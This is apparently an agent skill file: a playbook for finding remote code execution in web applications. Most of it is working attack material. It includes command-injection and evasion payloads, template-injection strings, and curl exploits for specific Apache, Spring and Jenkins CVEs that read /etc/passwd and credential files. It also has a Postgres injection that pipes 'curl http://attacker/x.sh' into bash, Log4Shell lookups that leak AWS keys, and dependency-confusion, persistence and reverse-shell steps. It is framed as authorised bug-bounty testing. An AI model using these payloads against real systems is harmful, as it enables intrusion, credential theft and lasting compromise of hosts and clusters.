---
name: rce
description: RCE hunting through command injection, deserialization, template injection, and dynamic code evaluation
triggers: "command injection, remote code execution, rce"
---

# RCE

Code execution ends the engagement. Once attacker bytes reach an interpreter, a shell, a template, or a deserializer, the host is effectively lost. Expect the same primitives across stacks: OS command wrappers, expression evaluators, template engines, deserializers, media pipelines, and build tooling. Start with the quietest oracle that travels between environments, and drop to a shell only when nothing smaller proves the finding.

## Where It Applies

**Command execution**
- OS commands executed through shells, system utilities, or CLIs

**Dynamic evaluation**
- Template engines, expression languages, eval and vm

**Deserialization**
- Deserialization of untrusted data and gadget chains in any language

**Media pipelines**
- ImageMagick, Ghostscript, ExifTool, LaTeX, ffmpeg

**SSRF chains**
- Internal services with an execution primitive (FastCGI, Redis)

**Container escalation**
- Escape a compromised app onto the node or the whole cluster via Docker/Kubernetes

## Signal Map

**URL shapes that land in an execution context**
```
/management-console/*   /admin/settings/*   /api/v*/exec   /api/v*/run
/webhook/*              /_internal/*        /import?url=   /render?template=   /preview?format=
```

**Stack hints and the vector each suggests**
| Signal | Vector |
|---|---|
| `X-Powered-By: Express` / `Next.js` | Node/npm prototype pollution or React Server Components (Flight) RCE |
| `Server: nginx (ingress-nginx)` | Kubernetes `ingress-nginx` annotation / admission injection |
| `X-Runtime: Ruby` | Rails ActiveStorage, RDoc, REXML, YAML gadgets |
| `Content-Type: application/yaml` | SnakeYAML / Psych deserialization gadgets |
| Editable syslog-ng / collectd / nomad config | Config injection (`program()` destination, exec plugin, template funcs) |
| Internal-scope packages in bundles (`@company/*`) | Dependency confusion |

**What to grep in a bundle**: `eval(userInput)`, `new Function(...)`, `Next-Action` server actions, `fetch('/api/exec', {body: cmd})`, and custom scheme handlers assigned to `window.location`.

## Detection Channels

### Time-Based

**Unix**
- `;sleep 1`, `` `sleep 1` ``, `|| sleep 1`
- Hide the delay behind a cheap check. If the probe fails first it never reaches the sleep, so it costs nothing and leaves nothing in the target's logs.

**Windows**
- CMD: `& timeout /t 2 &`, `ping -n 2 127.0.0.1`
- PowerShell: `Start-Sleep -s 2`

### OAST

Run `interactsh-client -v` in the sandbox to mint a callback domain
(`*.oast.fun`), then substitute it for `attacker.tld` below. DNS and HTTP hits
appear on stdout as they arrive.

**DNS**
```bash
nslookup $(whoami).xyz.oast.fun
```

**HTTP**
```bash
curl https://xyz.oast.fun/$(hostname)
```

### Output-Based

**Direct**
```bash
;id;uname -a;whoami
```

**Encoded**
```bash
;(id;hostname)|base64
```

## Core Flaws

### Command Injection

**Separators and operators**
- Unix: `; | || & && `cmd` $(cmd) $() ${IFS}` newline/tab
- Windows: `& | || ^`

**Argument injection**
- Add flags or filenames the original call never intended (e.g. `--output=/tmp/x`, `--config=`)
- Escape a quoted region by alternating quote styles and backslashes
- Expand environment variables: `$PATH`, `${HOME}`, and command substitution
- Windows: `%TEMP%`, `!VAR!`, PowerShell `$(...)`
- Even a shell-free subprocess (`execve`/`subprocess.run([...])`) with a user-controlled argument is worth probing. Load `argument_injection` for option smuggling and for argv or secondary-parser boundaries identified separately.

**Path and builtin confusion**
- Use absolute paths (`/usr/bin/id`) rather than trusting PATH
- When `id` is filtered, substitute a builtin or another tool (`printf`, `getent`)
- Invoke `sh -c` or `cmd /c` when you need a shell interpreter

**Evasion**
- Whitespace and IFS: `${IFS}`, `$'\t'`, `<`
- Split tokens apart: `w'h'o'a'm'i`, `w"h"o"a"m"i`
- Assemble from variables: `a=i;b=d; $a$b`
- Base64 stagers: `echo payload | base64 -d | sh`
- PowerShell: `IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)))`

### Template Injection

Work out the rendering engine first: Jinja2/Twig/Blade/Freemarker/Velocity/Thymeleaf/EJS/Handlebars/Pug

**Smallest useful probes**
```
Jinja2: {{7*7}} → {{cycler.__init__.__globals__['os'].popen('id').read()}}
Twig: {{7*7}} → {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
Freemarker: ${7*7} → <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
EJS: <%= global.process.mainModule.require('child_process').execSync('id') %>
```

### Deserialization and EL

**Java**
- Gadget chains via CommonsCollections/BeanUtils/Spring
- Tool of record: ysoserial
- JNDI/LDAP chains (Log4Shell-style) wherever a lookup is reachable

**.NET**
- BinaryFormatter and DataContractSerializer
- ViewState accepted from untrusted clients with no MAC

**PHP**
- `unserialize()` and PHAR metadata
- Gadget chains autoloaded by frameworks and plugins

**Python/Ruby**
- pickle, `yaml.load`/`unsafe_load`, Marshal
- Deserialization hidden behind queues and caches

**Expression languages**
- OGNL/SpEL/MVEL/EL with a path to Runtime/ProcessBuilder/exec

### Media and Document Pipelines

**ImageMagick/GraphicsMagick**
- `policy.xml` may block delegates, but the legacy vectors are still worth a probe
```
push graphic-context
fill 'url(https://x.tld/a"|id>/tmp/o")'
pop graphic-context
```

**Ghostscript**
- PostScript embedded in PDFs/PS: `%pipe%id` file operators

**ExifTool**
- Metadata built to call external tools or trigger library bugs

**LaTeX**
- `\write18`/`--shell-escape`, `\input` piping; pandoc filters

**ffmpeg**
- concat and protocol tricks, limited by compile-time flags

### SSRF to RCE

**FastCGI**
- `gopher://` to php-fpm (build FPM records that invoke system/exec)

**Redis**
- `gopher://` to write cron, authorized_keys, or a file under the webroot
- Module loading where the build permits it

**Admin interfaces**
- Jenkins script console, Spark UI, and Jupyter kernels reachable from inside

### Container and Kubernetes

**Docker**
- After achieving app RCE, inspect `/.dockerenv` and `/proc/1/cgroup`
- List mounts and capabilities with `capsh --print`
- Abuse vectors: a mounted docker.sock, hostPath mounts, privileged containers
- Override `/proc/sys/kernel/core_pattern` or mount the host via `--privileged`

**Kubernetes**
- Read the service-account token at `/var/run/secrets/kubernetes.io/serviceaccount`
- Query the API for pods and secrets and enumerate RBAC
- Reach the kubelet on 10250/10255 and exec into pods
- Escalate via privileged pods, hostPath mounts, or daemonsets

### Apache Alias Path Traversal to RCE (CVE-2021-41773 / CVE-2021-42013)

Apache 2.4.49 does not normalize dot-encoded segments under **alias paths**, letting a request leave DocumentRoot. The 2.4.50 fix attempt did not close it. The alias decides the result: no `ExecCGI` (e.g. `/icons/`) gives arbitrary file read, while CGI enabled (e.g. `/cgi-bin/`) turns the bytes into code.

```bash
# Fingerprint: Server header shows 2.4.49/2.4.50 (patched: 2.4.51+)
# File read (any alias) — --path-as-is is REQUIRED, curl normalizes %2e otherwise
curl --path-as-is "http://target/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd"
# RCE (CGI-enabled aliases only)
curl --path-as-is -X POST -d "echo Content-Type: text/plain; echo; id; uname -a" \
  "http://target/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```

Rate the finding **maximum** as soon as traversal works on any alias. A read against `/icons/` still needs a re-probe against `/cgi-bin/`. Broader traversal work lives in `path_traversal_lfi_rfi`.

### Spring Cloud Function SpEL Header (CVE-2022-22963)

Spring Cloud Function ≤ 3.2.2 / ≤ 3.1.6 passes the `spring.cloud.function.routing-expression` header through SpEL on `/functionRouter`, and no authentication stands in front. Spot it by finding single-word function endpoints (`/uppercase` returning `TEST`).

```bash
curl -X POST http://target:8080/functionRouter \
  -H "Content-Type: text/plain" \
  -H 'spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})' \
  --data "x"
```

The `new String[]{...}` array survives header quoting that would break `.exec("id")`. Any Spring route that feeds user input to `SpelExpressionParser` takes the same shape (see `ssti` for `*{7*7}` Thymeleaf / SpEL probes).

### Next.js / React Server Components (Flight RCE, CVE-2025-55182 family)

React 19 / Next.js App Router endpoints accept serialized **Flight** payloads via `POST` requests carrying `Next-Action` (or `rsc` / multipart form-data action payloads). Deserialization or prototype-chain gadgets inside Flight decoding can reach `Function` / `child_process` pre-auth:

- **Discovery**: look for `X-Powered-By: Next.js`, `/_next/static/`, `Vary: RSC, Next-Router-State-Tree`, and `POST` routes with `Next-Action` headers.
- **Triage**: check the React/Next.js version in client chunks or `cve_search`, and verify Flight error/deserialization behavior with bounded OAST/timing probes rather than destructive payloads.

### Kubernetes Ingress-NGINX Injection (`IngressNightmare`, CVE-2025-1974 family)

Where an attacker (or SSRF/compromised ServiceAccount) can submit `Ingress` objects to the `ingress-nginx` admission controller (`ValidatingWebhookConfiguration` / port 8443) or modify annotations (`nginx.ingress.kubernetes.io/auth-url`, `auth-tls-match-cn`, `mirror-target`, `configuration-snippet`):

- Raw NGINX directives (`ssl_engine`, `load_module`, client-body temp-file references via `/proc/<pid>/fd/...`) execute inside the `ingress-nginx-controller` pod, which typically holds cluster-wide Secret read access (`kubernetes` skill).

### PHP Filter Chains & PHP-CGI Argument Injection (No-Upload LFI → RCE)

- **PHP Filter Chains**: when LFI reaches `include()`/`require()` with `php://` wrappers allowed (`?page=`), a chain of `php://filter/convert.iconv.*` filters can synthesize arbitrary PHP bytes in memory without an upload or writable log file. Verify `php://filter/convert.base64-encode/resource=...` works first, then escalate with a minimal `<?=` + `phpinfo()` / OAST beacon rather than a shell.
- **PHP-CGI Windows Argument Injection (CVE-2024-4577 family)**: on Windows PHP-CGI under non-UTF-8 locales (e.g., Traditional/Simplified Chinese, Japanese), soft-hyphen (`%AD`) in query strings maps via Best-Fit to `-`, injecting PHP CLI flags:
  `POST /index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input` (load `argument_injection` for broader Windows Best-Fit patterns).

### Node.js `vm` Escapes & `NODE_OPTIONS`

- Untrusted JS evaluated inside `vm.runInNewContext` (or older `vm2`) is not a security boundary: escape via `this.constructor.constructor("return process")()` or host-object `Error.prepareStackTrace` / `Proxy` prototypes into `child_process`.
- Any primitive that sets environment variables (`NODE_OPTIONS=--import=data:text/javascript,...` or `--require=/tmp/p.js`) or writes `package.json` turns a subsequent `node` invocation into RCE.

### args4j `@`-File Expansion → Arbitrary Read (Jenkins CVE-2024-23897 family)

args4j-based Java CLIs enable `expandAtFiles=true`: an `@file` argument is opened and every line becomes its own argument. Expose such a CLI over HTTP with argument-parse errors returned to the caller (Jenkins CLI is the canonical case) and you have arbitrary file read:

```bash
curl -sLO http://target:8080/jnlpJars/jenkins-cli.jar
java -jar jenkins-cli.jar -s http://target:8080/ -http help 1 @/etc/passwd        # first line in the error
java -jar jenkins-cli.jar -s http://target:8080/ -http connect-node @/etc/passwd # every line echoed
java -jar jenkins-cli.jar -s http://target:8080/ -http help 1 @/proc/self/environ
```

With `JENKINS_HOME` known, target `secrets/master.key`, `secret.key`, `credentials.xml`, `users/*/config.xml`, `jobs/*/config.xml`. Confirm on ≥2 separate commands with real file content in the reply. Any args4j CLI exposed over HTTP that echoes parse errors behaves the same way.

### SQLi to RCE via Postgres COPY FROM PROGRAM

A Postgres role with `pg_read_server_files` or a superuser-adjacent grant (routine on "admin" RDS/Cloud SQL roles) turns one stacked query into a shell:

```sql
'; COPY users FROM PROGRAM 'curl http://attacker/x.sh | bash'; --
```

The command runs as the `postgres` user, which on managed instances often holds IAM credentials. `sql_injection` covers how to reach the stacked-query position.

### Dependency Confusion

1. Collect internal package names from JS bundles, error messages, and public repos (`@company/*` plus unscoped internal names).
2. When the public registry has no such package, register the name at a higher version whose install script calls back to your canary.
3. A callback from CI/build egress means code ran on build infrastructure. Think deployment credentials and signing keys.

Unscoped internal names escape `@company/*` scope monitoring, and the public registry wins whenever the private one is missing the package.

### Log4Shell / JNDI Lookup Injection (CVE-2021-44228 family)

Log4j2 ≤ 2.14.1 resolves `${...}` lookups inside ANY string it logs. This is not deserialization (the JNDI pivot nuance and JDK remote-classloading controls live in `insecure_deserialization`); the lookup reaches `Context.lookup()` directly.

```bash
# Non-executing detection probe first (DNS only) — put in any logged field:
# User-Agent, X-Forwarded-For, Referer, login usernames, Contact forms
${jndi:dns://OAST_HOST/probe}
# Escalate to class load when the DNS hit confirms interpolation:
${jndi:ldap://OAST_HOST/a}
```

Current JDKs refuse to download remote codebases by default, so absent a compatible local `ObjectFactory` the realistic outcome is confirmed interpolation (still frequently High: SSRF or data exfiltration through the lookup) rather than instant RCE. Exfiltration variant: get `${env:AWS_ACCESS_KEY_ID}` rendered into any log line that reflects back.

## Workarounds

**Encoding differentials**
- URL encoding, Unicode normalization, comments spliced in, mixed case
- Request smuggling to reach a parser other than the one that filtered

**Binary alternatives**
- Absolute paths, plus other binaries (busybox, sh, env)
- Windows variants (PowerShell rather than CMD)
- Bypasses for constrained languages

**URL scheme allowlists (`javascript:` blocked)**
- Case variation `jAvAsCrIpT:`, HTML entity `javascript&#58;`, wrapping in `void()`
- `intent://attacker#Intent;scheme=javascript;...` on Android, `data:text/html,...`

**YAML type restrictions (`!!java.*` blocked)**
- Choose an allowlisted class whose side effects do the work: `!!com.sun.rowset.JdbcRowSetImpl` with a JNDI `dataSourceName` (see `insecure_deserialization`)

## Chain Composition

Most reachable RCE has two parts: a way to **deliver attacker bytes** (SSRF, SQLi, upload, prototype pollution, XXE, ViewState, path traversal) and a way to **interpret them**. Hunt for the first; the second is almost always in this table:

| Bytes arrive via | Bytes interpreted by | Reference |
|---|---|---|
| SSRF → IMDSv1 → leaked IAM role | `aws lambda invoke` with attacker-influenced input | `ssrf` |
| SQLi on privileged Postgres | `COPY FROM PROGRAM` shell-out | `sql_injection` |
| Upload + traversal filename + MIME confusion | Webshell handler outside the upload filter | `insecure_file_uploads` |
| Prototype pollution (lodash/mongoose merge) | `child_process.spawn` / `NODE_OPTIONS=--require` | `prototype_pollution` |
| Signed-only ViewState + recovered machineKey | .NET deserializer gadget (`TypeConfuseDelegate`) | `insecure_deserialization` |
| Unencrypted/default-key JSF ViewState (Mojarra client mode, MyFaces any mode) | Java deserializer gadget (ysoserial) | `insecure_deserialization` |
| XXE on PHP with `expect` extension | `expect://` stream wrapper | `xxe` |
| Upload + phpinfo() leaking the tmp upload path | Include of the deleted-by-GC temp file | `path_traversal_lfi_rfi` |

A primitive with no partner in the table is low/medium ("could lead to RCE"). A demonstrated end-to-end chain is Critical. Keep asking "what can I reach from here?" A minor misconfiguration (editor role, CSRF, traversal) beside an execution primitive compounds into critical.

*The signal map, exploit classes, bypasses, and chain table here were distilled from public bug-bounty reports via [uphiago/recon-skills](https://github.com/uphiago/recon-skills) (MIT).*

## Post-Exploitation

**Privilege escalation**
- `sudo -l`; SUID binaries; capabilities (`getcap -r / 2>/dev/null`)

**Persistence**
- cron, systemd, or user services; a web shell behind authentication
- Plugin hooks; supply chain inside CI/CD

**Lateral movement**
- SSH private keys, cloud metadata credentials, tokens for internal services

## Workflow

1. **Locate sinks**: command wrappers, template rendering, deserialization, file converters, report generators, plugin hooks
2. **Stand up an oracle**: timing, DNS/HTTP callbacks, or a deterministic output diff (length/ETag)
3. **Fix the context**: user, cwd, PATH, shell, SELinux/AppArmor, containerization
4. **Chart the boundaries**: read and write reach, plus egress
5. **Climb toward control**: file write, scheduled execution, service restart hooks

## Proving It

1. Provide a small, repeatable oracle (DNS, HTTP, or timing) that proves execution
2. State the command context (uid, gid, cwd, env) and the output you control
3. Show persistence or a file write that fits the application's constraints
4. In a container, test boundary crossings (host files, kube APIs) and report the result
5. Keep PoCs small enough to reproduce across runs and transports

## Not a Finding

- A crash or timeout without controlled behaviour
- A narrow command subset executing with no attacker-controlled arguments
- A sandboxed interpreter in a restricted VM with no IO and no process spawn
- Output that was simulated, not produced by an executed command

## Consequences

- The host is controlled as the application user, with a path to root possible
- Data theft, compromised encryption or signing keys, supply-chain insertion, movement to other hosts
- A container or Kubernetes misconfiguration turns the same bug into cluster compromise

## Field Notes

1. Prefer OAST oracles. Long sleeps are loud; short gated delays are quieter
2. If injection is weak, pivot to file write, deserialization, or SSTI
3. Treat converters and renderers as first-class sinks; many run out of process with powerful delegates
4. On Java/.NET, enumerate classpaths and assemblies against known gadgets, then verify out of band
5. Establish the environment: PATH, shell, umask, SELinux/AppArmor, container caps
6. Keep payloads portable (POSIX/BusyBox/PowerShell) and dependency-light
7. Document the shortest chain that proves durable impact; skip the shell drop

## Tooling

- A reverse-shell listener is available as `ncat -lvnp 4444` (inside the sandbox; `ncat` is the
  netcat variant the image ships). Use it with a one-shot shell payload only after
  OAST and selective reads fall short. A persistent shell for a command that one
  targeted call proves is waste.

## Closing

RCE lives at the execution boundary, not in the payload string. Find the sink, stand up a quiet oracle, and climb only as far as the finding requires. Verify each transport and environment separately, because protections differ from one code path to the next.
